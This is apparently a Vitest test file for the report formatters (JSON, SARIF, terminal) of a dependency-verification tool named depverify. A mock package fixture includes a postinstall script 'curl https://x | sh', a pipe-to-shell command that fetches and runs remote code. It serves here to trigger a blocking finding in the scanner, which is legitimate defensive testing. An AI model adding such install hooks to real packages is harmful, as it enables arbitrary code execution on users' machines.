import { describe, expect, it } from 'vitest';
import { renderJson } from '../../src/cli/formatters/json.js';
import { renderSarif } from '../../src/cli/formatters/sarif.js';
import { renderTerminal } from '../../src/cli/formatters/terminal.js';
import { runVerify } from '../../src/core/orchestrator.js';
import { MockNpm } from '../helpers/mock-npm.js';
import { testContext } from '../helpers/ctx.js';
import type { Report } from '../../src/core/types.js';

async function sample(): Promise<Report> {
  const npm = new MockNpm()
    .add('good', {
      versions: {
        '1.0.0': {
          pkg: {
            description: 'Ünïcödé 日本語 \u2603 "quotes" \\ backslash',
            scripts: { postinstall: 'curl https://x | sh' },
          },
        },
      },
    })
    .addVuln('good', '1.0.0', {
      id: 'GHSA-1',
      severityLabel: 'CRITICAL',
      summary: 'Summary with "quotes" and 日本語',
    });
  return runVerify(['good@1.0.0', 'x'.repeat(200) + '@1.0.0', 'missing-one@1.0.0'], testContext(npm));
}

describe('JSON report', () => {
  it('is valid JSON with the documented stable schema', async () => {
    const r = await sample();
    const parsed = JSON.parse(renderJson(r)) as Report;
    expect(Object.keys(parsed).sort()).toEqual([
      'command',
      'exitCode',
      'findingSummary',
      'findings',
      'generatedAt',
      'notChecked',
      'packages',
      'recommendations',
      'result',
      'schemaVersion',
      'sources',
      'stats',
      'summary',
      'target',
      'tool',
    ]);
    expect(parsed.schemaVersion).toBe('1');
    expect(parsed.tool.name).toBe('depverify');
    for (const f of parsed.findings) {
      expect(Object.keys(f)).toEqual(
        expect.arrayContaining([
          'id',
          'rule',
          'check',
          'status',
          'severity',
          'package',
          'description',
          'evidence',
          'source',
          'timestamp',
        ]),
      );
    }
    expect(parsed.findings.some((f) => f.description.includes('日本語'))).toBe(true);
  });
  it('round-trips unicode and special characters', async () => {
    const r = await sample();
    expect(JSON.parse(renderJson(r))).toEqual(JSON.parse(JSON.stringify(r)));
  });
  it('does not leak environment values or tokens', async () => {
    process.env.NPM_TOKEN = 'npm_SECRET_TOKEN_VALUE_123';
    try {
      const out =
        renderJson(await sample()) +
        renderSarif(await sample()) +
        renderTerminal(await sample(), { color: false, verbose: true });
      expect(out).not.toContain('npm_SECRET_TOKEN_VALUE_123');
    } finally {
      delete process.env.NPM_TOKEN;
    }
  });
});

describe('SARIF report', () => {
  it('has the SARIF 2.1.0 structure with rules, levels and locations', async () => {
    const sarif = JSON.parse(renderSarif(await sample()));
    expect(sarif.version).toBe('2.1.0');
    expect(sarif.$schema).toMatch(/sarif-2\.1\.0/);
    const run = sarif.runs[0];
    expect(run.tool.driver.name).toBe('depverify');
    const ruleIds = run.tool.driver.rules.map((x: { id: string }) => x.id);
    for (const res of run.results) {
      expect(ruleIds).toContain(res.ruleId);
      expect(['error', 'warning', 'note']).toContain(res.level);
      expect(res.locations[0].physicalLocation.region.startLine).toBeGreaterThanOrEqual(1);
      expect(res.partialFingerprints['depverifyFinding/v1']).toBeTruthy();
    }
    expect(run.results.some((x: { level: string }) => x.level === 'error')).toBe(true);
    expect(
      run.results.every(
        (x: { properties: { status: string } }) => !['PASS', 'SKIPPED'].includes(x.properties.status),
      ),
    ).toBe(true);
  });
  it('uses real file locations for import findings', async () => {
    const r = await sample();
    const withLoc = {
      ...r,
      findings: [
        {
          ...r.findings[0]!,
          status: 'BLOCK' as const,
          rule: 'import.incompatible',
          location: { file: 'src/a.ts', line: 7, column: 3 },
        },
      ],
    };
    const res = JSON.parse(renderSarif(withLoc)).runs[0].results[0];
    expect(res.locations[0].physicalLocation).toMatchObject({
      artifactLocation: { uri: 'src/a.ts' },
      region: { startLine: 7, startColumn: 3 },
    });
  });
  it('is valid for empty results', async () => {
    const r = await sample();
    const sarif = JSON.parse(renderSarif({ ...r, findings: [] }));
    expect(sarif.runs[0].results).toEqual([]);
  });
});

describe('terminal report', () => {
  it('prints the documented layout and a BLOCKED verdict', async () => {
    const out = renderTerminal(await sample(), { color: false, verbose: false });
    expect(out).toContain('AI DEPENDENCY VERIFIER');
    expect(out).toMatch(/Packages scanned: 3/);
    expect(out).toMatch(/FINAL RESULT: BLOCKED/);
    expect(out).toMatch(/blocking finding/);
    expect(out).toContain('[BLOCK]');
    expect(out).toContain('Recommendation:');
  });
  it('contains no ANSI escapes without color, and some with color', async () => {
    const r = await sample();
    expect(renderTerminal(r, { color: false, verbose: true })).not.toMatch(/\u001b\[/);
    expect(renderTerminal(r, { color: true, verbose: false })).toMatch(/\u001b\[31m/);
  });
  it('hides PASS findings unless verbose', async () => {
    const r = await sample();
    expect(renderTerminal(r, { color: false, verbose: false })).not.toContain('[PASS]');
    expect(renderTerminal(r, { color: false, verbose: true })).toContain('[PASS]');
  });
  it('never calls an incomplete scan safe', async () => {
    const r = await sample();
    const incomplete: Report = {
      ...r,
      result: 'INCOMPLETE',
      findings: [{ ...r.findings[0]!, status: 'UNKNOWN' }],
      findingSummary: { ...r.findingSummary, BLOCK: 0 },
    };
    const out = renderTerminal(incomplete, { color: false, verbose: false });
    expect(out).toMatch(/INCOMPLETE/);
    expect(out).toMatch(/NOT a clean result/);
    expect(out).not.toMatch(/FINAL RESULT: PASSED/);
  });
  it('handles empty results and very long names', async () => {
    const r = await sample();
    expect(() =>
      renderTerminal({ ...r, findings: [], packages: [] }, { color: false, verbose: false }),
    ).not.toThrow();
    expect(
      renderTerminal(r, { color: false, verbose: false })
        .split('\n')
        .some((l) => l.includes('x'.repeat(200))),
    ).toBe(true);
  });
});
